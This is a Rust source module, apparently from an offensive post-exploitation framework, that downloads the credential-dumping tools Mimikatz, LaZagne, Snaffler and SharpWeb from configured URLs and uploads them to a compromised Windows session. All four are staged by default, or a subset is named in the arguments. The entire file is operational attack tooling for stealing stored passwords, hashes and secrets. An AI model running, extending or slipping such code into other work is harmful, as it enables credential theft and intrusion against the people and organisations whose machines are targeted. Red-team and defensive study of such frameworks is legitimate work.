//! Module: upload Windows credential dumping tools.

use crate::core::App;
use crate::error::Result;
use crate::modules::{upload_archive, upload_url, urls, wrong_os, Module};
use crate::session::Os;

/// Upload Mimikatz, LaZagne, Snaffler and SharpWeb.
pub struct UploadCredumpScripts;

impl Module for UploadCredumpScripts {
    fn name(&self) -> &'static str {
        "upload_credump_scripts"
    }

    fn category(&self) -> &'static str {
        "Credential Dumping"
    }

    fn description(&self) -> &'static str {
        "Upload Mimikatz, LaZagne, Snaffler, SharpWeb"
    }

    fn run(&self, app: &mut App, session_id: u32, args: &str) -> Result<()> {
        let Some(meta) = app.session_meta(session_id) else {
            return Ok(());
        };
        if meta.os != Some(Os::Windows) {
            return wrong_os(app, "Windows");
        }
        let requested: Vec<String> = if args.trim().is_empty() {
            vec![
                "mimikatz".to_string(),
                "lazagne".to_string(),
                "snaffler".to_string(),
                "sharpweb".to_string(),
            ]
        } else {
            args.split_whitespace()
                .map(|s| s.to_ascii_lowercase())
                .collect()
        };
        for tool in requested {
            match tool.as_str() {
                "mimikatz" => {
                    if let Some(url) = urls::url("mimikatz") {
                        upload_archive(app, session_id, url, None, false, None);
                    }
                }
                "lazagne" => {
                    if let Some(url) = urls::url("lazagne") {
                        upload_url(app, session_id, url, None);
                    }
                }
                "snaffler" => {
                    if let Some(url) = urls::url("snaffler") {
                        upload_url(app, session_id, url, None);
                    }
                }
                "sharpweb" => {
                    if let Some(url) = urls::url("sharpweb") {
                        upload_url(app, session_id, url, None);
                    }
                }
                other => app.logger.error(&format!("Unknown tool: {other}")),
            }
        }
        Ok(())
    }
}
